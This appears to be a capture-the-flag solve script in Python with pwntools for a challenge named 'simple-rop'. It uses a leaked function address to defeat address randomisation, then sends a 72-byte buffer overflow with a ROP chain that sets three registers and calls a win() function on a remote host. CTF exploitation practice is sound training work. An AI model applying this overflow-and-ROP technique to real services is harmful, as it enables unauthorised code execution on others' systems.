from pwn import *

elf = ELF('simple-rop/chal') # nc 34.170.146.252 31640
context.binary = elf
p = remote('34.170.146.252',31640)

p.recvuntil(b'address of win function: ')
win_addr = int(p.recvline().strip(), 16)
log.info(f"win() at {hex(win_addr)}")

base = win_addr - elf.symbols['win']
log.info(f"base at {hex(base)}")

pop_rdi = base + 0x11e9
pop_rsi = base + 0x11eb
pop_rdx = base + 0x11ed

OFFSET = 72  

payload  = b'A' * OFFSET
payload += p64(pop_rdi) + p64(0xdeadbeefcafebabe)
payload += p64(pop_rsi) + p64(0x1122334455667788)
payload += p64(pop_rdx) + p64(0xabcdabcdabcdabcd)
payload += p64(win_addr)

p.sendlineafter(b'input > ', payload)
p.interactive()